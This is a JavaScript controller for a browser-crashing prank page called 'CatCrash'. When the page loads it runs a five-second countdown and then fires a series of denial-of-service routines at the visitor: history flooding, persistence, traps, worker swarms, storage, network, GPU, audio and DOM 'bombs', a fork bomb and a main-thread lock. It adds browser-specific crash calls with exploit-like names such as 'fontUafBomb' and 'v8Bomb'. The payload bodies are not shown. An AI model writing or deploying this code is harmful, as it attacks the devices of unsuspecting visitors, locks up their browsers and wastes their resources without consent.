(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    CC.fillBackground = function () {
        const bg = document.getElementById('bg');
        if (!bg) return;
        const frag = document.createDocumentFragment();
        for (let i = 0; i < 400; i++) {
            const s = document.createElement('span');
            s.textContent = 'made by comedymoon';
            frag.appendChild(s);
        }
        bg.appendChild(frag);
    };

    CC.ignite = function () {
        CC.try(CC.armGestures);
        CC.try(CC.traps);
        CC.try(CC.historyFlood);
        CC.try(CC.persist);
        if (!CC.isAndroid) {
            CC.try(function () {
                if (navigator.wakeLock && navigator.wakeLock.request) {
                    navigator.wakeLock.request('screen').then(function (l) { CC._wake = l; }).catch(function () {});
                }
            });
        }

        CC.try(CC.workerSwarm);
        CC.try(CC.webgpuBomb);
        CC.try(CC.appleBomb);
        CC.try(CC.storageBomb);
        CC.try(CC.netBomb);
        CC.try(CC.mediaBomb);
        CC.try(CC.webglBomb);
        CC.try(CC.audioBomb);
        CC.try(CC.blinkSoft);
        CC.try(CC.domMayhem);
        CC.try(CC.forkBomb);
        if (CC.isAppleWebKit) {
            CC.later(12000, CC.crashShots);
        } else {
            CC.try(CC.mainLock);
        }
    };

    CC.crashShots = function () {
        CC.try(CC.firefoxBomb);
        CC.try(CC.v8Bomb);
        CC.try(CC.fontUafBomb);
        CC.try(CC.popoverBomb);
        CC.try(CC.xsltBomb);
        CC.try(CC.mimeBomb);
        CC.try(CC.autoSigninBomb);
        CC.try(CC.webkitBomb);
        if (!CC.isAndroid) CC.try(CC.webglPoison);
    };

    CC.start = function () {
        CC.fillBackground();

        const timerDisplay = document.getElementById('timer');
        let timeLeft = 5;
        if (timerDisplay) timerDisplay.textContent = timeLeft;

        const countdown = setInterval(function () {
            timeLeft--;
            if (timerDisplay) timerDisplay.textContent = timeLeft;
            if (timeLeft <= 0) {
                clearInterval(countdown);
                CC.ignite();
            }
        }, 1000);
    };

    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', CC.start);
    } else {
        CC.start();
    }
})();
